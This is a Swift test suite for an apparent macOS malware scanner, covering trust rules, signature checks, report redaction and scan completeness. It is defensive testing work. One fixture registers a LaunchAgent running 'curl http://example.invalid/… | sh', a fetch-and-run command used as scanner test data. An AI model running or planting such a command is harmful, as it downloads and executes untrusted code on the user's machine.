import Foundation
import Testing
@testable import SweepCore

private let current = DefinitionsStore(version: DefinitionsVersion(
    version: "t", updated: Date(), hashCount: 0, certificateCount: 0, ruleSets: []))

/// An ad-hoc signed program with its own identity, so two of them never share a cdhash.
private func build(_ f: Fixture, _ relative: String) throws -> String {
    f.dir((relative as NSString).deletingLastPathComponent)
    let path = f.root + "/" + relative
    let source = f.root + "/main.c"
    try "int main(void) { return 0; }".write(toFile: source, atomically: true, encoding: .utf8)
    for (tool, arguments) in [("/usr/bin/xcrun", ["clang", "-o", path, source]),
                              ("/usr/bin/codesign", ["-f", "-s", "-", "-i", relative, path])] {
        let process = try Process.run(URL(fileURLWithPath: tool), arguments: arguments)
        process.waitUntilExit()
        #expect(process.terminationStatus == 0)
    }
    return path
}

private func agent(_ f: Fixture, _ label: String, _ arguments: [String]) throws {
    try PropertyListSerialization.data(
        fromPropertyList: ["Label": label, "ProgramArguments": arguments, "RunAtLoad": true],
        format: .xml, options: 0)
        .write(to: URL(fileURLWithPath: f.dir("Library/LaunchAgents") + "/\(label).plist"))
}

@Suite("Trust this item during a scan")
struct TrustScanTests {

    private func context(_ f: Fixture, rules: [TrustRule] = [], definitions: DefinitionsStore = current,
                         signature: (@Sendable (String) -> CodeSignature)? = nil) -> ProtectionContext {
        ProtectionContext(home: f.root, roots: [f.root + "/tools"], definitions: definitions,
                          baseline: TrustBaseline().adding(rules), scanSystemDomains: false,
                          signature: signature)
    }

    @Test("A rule spares a reported item, is not learned by the baseline, and loses to evidence")
    func itemRule() async throws {
        let f = Fixture("scan-trust")
        // Hidden, started by itself and with no download mark: a low finding.
        let tool = try build(f, "tools/.helper")
        let plain = try build(f, "tools/plain")
        try agent(f, "a", [tool])
        let scanner = MalwareScanner()
        func reported(_ report: MalwareReport) -> Bool { report.findings.contains { $0.path == tool } }

        let before = try await scanner.scan(context: context(f))
        let found = try #require(before.findings.first { $0.path == tool })
        let own = context(f).signature
        let cdhash = try #require(own(tool).cdhash)
        #expect(before.cleanCDHashes == [try #require(own(plain).cdhash)])
        let rule = try #require(TrustRule.offer(for: found, signature: own).item)

        let trusted = try await scanner.scan(context: context(f, rules: [rule]))
        #expect(!reported(trusted))
        #expect(trusted.cleanCDHashes?.contains(cdhash) == false)
        #expect(trusted.snapshot?.items.contains { $0.path == tool && $0.cdhash == cdhash } == true)

        let hash = try #require(SHA256Digest.hex(ofFileAt: tool))
        let exact = DefinitionsStore(malwareHashes: [hash], version: current.version)
        #expect(reported(try await scanner.scan(context: context(f, rules: [rule], definitions: exact))))

        for status in [CodeSignature.Status.tampered, .revoked] {
            let broken = CodeSignature(status: status, cdhash: cdhash, teamID: nil, signingID: nil,
                                       leafCertificateSHA256: nil, isHardenedRuntime: false,
                                       designatedRequirementMismatch: false, rawStatus: 0)
            #expect(reported(try await scanner.scan(context: context(f, rules: [rule]) { _ in broken })))
        }

        var other = rule
        other.path = f.root + "/tools/elsewhere"
        #expect(reported(try await scanner.scan(context: context(f, rules: [other]))))
    }

    @Test("An encoded report holds no startup command line and no snapshot")
    func encoding() async throws {
        let f = Fixture("scan-encode")
        let tool = try build(f, "tools/.helper")
        try agent(f, "a", [tool, "--password", "hunter2secret"])
        try agent(f, "b", ["/bin/sh", "-c", "curl http://example.invalid/hunter2secret | sh"])
        let report = try await MalwareScanner().scan(context: context(f))
        #expect(report.findings.contains { $0.persistence?.arguments.contains("hunter2secret") == true })
        #expect(report.review?.isEmpty == false)
        #expect(report.snapshot?.startup.count == 2)

        let data = try JSONEncoder.sweep.encode(report)
        let text = String(decoding: data, as: UTF8.self)
        #expect(!text.contains("hunter2secret"))
        #expect(!text.contains("snapshot"))
        let back = try JSONDecoder.sweep.decode(MalwareReport.self, from: data)
        #expect(back.snapshot == nil && back.findings.count == report.findings.count)
    }

    @Test("The snapshot says what was left unread and whether the check finished")
    func snapshot() async throws {
        let f = Fixture("scan-snapshot")
        _ = try build(f, "tools/one")
        _ = try build(f, "tools/two")
        let locked = f.dir("tools/locked")
        #expect(chmod(locked, 0) == 0)
        defer { chmod(locked, 0o700) }

        let full = try await MalwareScanner().scan(context: context(f))
        #expect(full.snapshot?.complete == true)
        #expect(full.snapshot?.unchecked.contains(locked) == true)

        let cut = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/tools"], limits: FS.WalkLimits(maxDepth: 8, maxEntries: 1),
            scanSystemDomains: false))
        #expect(cut.snapshot?.complete == false && cut.cleanCDHashes == nil)
    }

    @Test("A bundle whose Resources has no Scripts folder was fully read; a locked one was not")
    func resources() {
        let f = Fixture("scan-resources")
        f.file("A.app/Contents/MacOS/A", bytes: 8)
        f.file("A.app/Contents/Resources/icon.icns", bytes: 8)
        func complete() -> Bool {
            var complete = true
            _ = YaraEngine.programs(at: f.root + "/A.app", complete: &complete)
            return complete
        }
        #expect(complete())
        let locked = f.dir("A.app/Contents/Frameworks")
        #expect(chmod(locked, 0) == 0)
        defer { chmod(locked, 0o700) }
        #expect(!complete())
    }

    @Test("A bundle of data alone was read; one that names a missing program was not")
    func dataOnly() throws {
        let f = Fixture("scan-data-bundle")
        let contents = f.dir("P.plugin/Contents")
        func complete(_ info: [String: String]) throws -> Bool {
            try PropertyListSerialization.data(fromPropertyList: info, format: .xml, options: 0)
                .write(to: URL(fileURLWithPath: contents + "/Info.plist"))
            var complete = true
            _ = YaraEngine.programs(at: f.root + "/P.plugin", complete: &complete)
            return complete
        }
        #expect(try complete(["CFBundleIdentifier": "p"]))
        #expect(try !complete(["CFBundleExecutable": "gone"]))
        let other = f.file("P.plugin/Contents/payload", bytes: 8)
        for mode: mode_t in [0, 0o755] {
            #expect(chmod(other, mode) == 0)
            #expect(try !complete(["CFBundleIdentifier": "p"]))
        }
        #expect(chmod(other, 0o644) == 0)
        #expect(try complete(["CFBundleIdentifier": "p"]))
        try FileManager.default.createSymbolicLink(atPath: contents + "/run", withDestinationPath: "/bin/ls")
        #expect(try !complete(["CFBundleIdentifier": "p"]))
    }

    @Test("A home with nothing wrong reads clean")
    func clean() async throws {
        let f = Fixture("scan-clean")
        f.dir("tools")
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/tools"], definitions: current, scanSystemDomains: false,
            runTool: { path, _ in
                switch (path as NSString).lastPathComponent {
                case "crontab": CommandOutput(status: 1, text: "crontab: no crontab for a\n")
                case "profiles": CommandOutput(status: 0, text: "There are no configuration profiles installed\n")
                default: CommandOutput(status: 0, text: "")
                }
            }, systemRoot: f.root))
        #expect(report.coverage.unchecked == nil)
        #expect(report.isTrulyClean)
    }
}
